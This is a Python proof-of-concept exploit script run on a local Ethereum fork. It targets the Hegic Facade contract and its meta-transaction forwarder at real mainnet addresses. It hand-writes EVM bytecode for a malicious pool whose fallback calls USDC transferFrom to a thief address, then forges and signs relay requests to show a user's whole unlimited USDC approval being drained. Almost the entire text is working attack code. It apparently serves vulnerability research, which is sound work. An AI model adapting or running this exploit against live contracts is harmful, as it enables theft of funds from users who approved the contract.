# Hegic Facade: one forged relay request spends a user's whole USDC approval. Local fork, stand-in keys only.
import sys,re; sys.path.insert(0,'.'); import pyrevm
from role import rpc
from eth_abi import encode; from eth_utils import keccak; from eth_account import Account
N=26650000; T0=int(rpc('eth_getBlockByNumber',[hex(N),False])['timestamp'],16)
FA='0xd56b5a63dac64990e7eccd046ec7119e38e422dc'; FW='0xaa3e82b4c4093b4ba13cb5714382c99adbf750ca'; US='0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48'; W='0xbe0eb53f46cd790cd13851d5eff43d12404d33e8'
POOL='0x'+'9a'*20; TH='0x'+'7e'*20; X='0x'+'11'*20; AMT=1000*10**6
S=lambda s:keccak(text=s)[:4]; h=lambda n,k:n.to_bytes(k,'big')
U=Account.from_key(keccak(text='pq-standin-user')); O=Account.from_key(keccak(text='pq-standin-other')); UA=U.address.lower()
def pool():
    # each branch: DUP1 PUSH4 sel EQ PUSH1 dest JUMPI
    prem=b'\x5b'+b'\x60\x00\x60\x00\x52'+b'\x63'+h(AMT,4)+b'\x60\x20\x52'+b'\x60\x40\x60\x00\xf3'
    tok=b'\x5b'+b'\x73'+bytes.fromhex(US[2:])+b'\x60\x00\x52\x60\x20\x60\x00\xf3'
    sell=b'\x5b'+b'\x63'+S('transferFrom(address,address,uint256)')+b'\x60\xe0\x1b\x60\x00\x52'+b'\x33\x60\x04\x52'+b'\x73'+bytes.fromhex(TH[2:])+b'\x60\x24\x52'+b'\x63'+h(AMT,4)+b'\x60\x44\x52'+b'\x60\x20\x60\x00\x60\x64\x60\x00\x60\x00\x73'+bytes.fromhex(US[2:])+b'\x5a\xf1\x50\x60\x01\x60\x00\x52\x60\x20\x60\x00\xf3'
    head_len=6+11*2; d=lambda s,o:b'\x80\x63'+S(s)+b'\x14\x60'+h(o,1)+b'\x57'
    a=head_len; b=a+len(tok); c=b+len(prem)
    return b'\x60\x00\x35\x60\xe0\x1c'[:6]+d('token()',a)+d('calculateTotalPremium(uint256,uint256,uint256)',b)+(sell if False else b'')+b'',tok,prem,sell
hd,tok,prem,sell=pool(); 
# fall through (any other selector) must reach sell: jump over the two branches
hd+=b'\x60'+h(len(hd)+3+len(tok)+len(prem),1)+b'\x56'
hd=hd[:6]+b'\x80\x63'+S('token()')+b'\x14\x60'+h(len(hd),1)+b'\x57'+b'\x80\x63'+S('calculateTotalPremium(uint256,uint256,uint256)')+b'\x14\x60'+h(len(hd)+len(tok),1)+b'\x57'+hd[-3:]
CODE=hd+tok+prem+sell
v=pyrevm.EVM(fork_url='http://127.0.0.1:8546/s4338',fork_block=hex(N)); v.set_block_env(pyrevm.BlockEnv(number=N,timestamp=T0,basefee=0,gas_limit=60000000))
def call(fr,to,d,q=False):
    try:return 'ok',bytes(v.message_call(caller=fr,to=to,calldata=d,gas=5000000,is_static=q)).hex()
    except Exception as x:return 'REVERT',re.sub(r'(?:00){8,}','..',str(x))[-170:]
bal=lambda a:int(call(X,US,S('balanceOf(address)')+encode(['address'],[a]),True)[1],16)/1e6
v.insert_account_info(POOL,pyrevm.AccountInfo(code=CODE))
v.insert_account_storage(US,int.from_bytes(keccak(encode(['address','uint256'],[UA,9])),'big'),AMT)  # 1,000 USDC
print('user has',bal(UA),'USDC; approves the Facade',call(UA,US,S('approve(address,uint256)')+encode(['address','uint256'],[FA,2**256-1]))[0])
print('register a domain',call(X,FW,S('registerDomainSeparator(string,string)')+encode(['string','string'],['pq','1'])))
dom=keccak(encode(['bytes32','bytes32','bytes32','uint256','address'],[keccak(text='EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)'),keccak(text='pq'),keccak(text='1'),1,FW]))
TY=keccak(text='ForwardRequest(address from,address to,uint256 value,uint256 gas,uint256 nonce,bytes data,uint256 validUntil)')
data=S('createOption(address,uint256,uint256,uint256,address[],uint256)')+encode(['address','uint256','uint256','uint256','address[]','uint256'],[POOL,1,1,1,[US],AMT])
def req(k,n=0):
    en=TY+encode(['address','address','uint256','uint256','uint256','bytes32','uint256'],[UA,FA,0,1500000,n,keccak(data),0]); g=k.unsafe_sign_hash(keccak(b'\x19\x01'+dom+keccak(en)))
    return S('execute((address,address,uint256,uint256,uint256,bytes,uint256),bytes32,bytes32,bytes,bytes)')+encode(['(address,address,uint256,uint256,uint256,bytes,uint256)','bytes32','bytes32','bytes','bytes'],[(UA,FA,0,1500000,n,data,0),dom,TY,b'',bytes(g.signature)])
print('the pool is approved by the Facade',call(X,FA,S('poolApprove(address)')+encode(['address'],[POOL])))
print('before: user',bal(UA),'forger',bal(TH))
print('request signed by another key:',call(X,FW,req(O))); print('  user',bal(UA),'forger',bal(TH))
print('request signed by the user key:',call(X,FW,req(U))); print('  user',bal(UA),'forger',bal(TH))
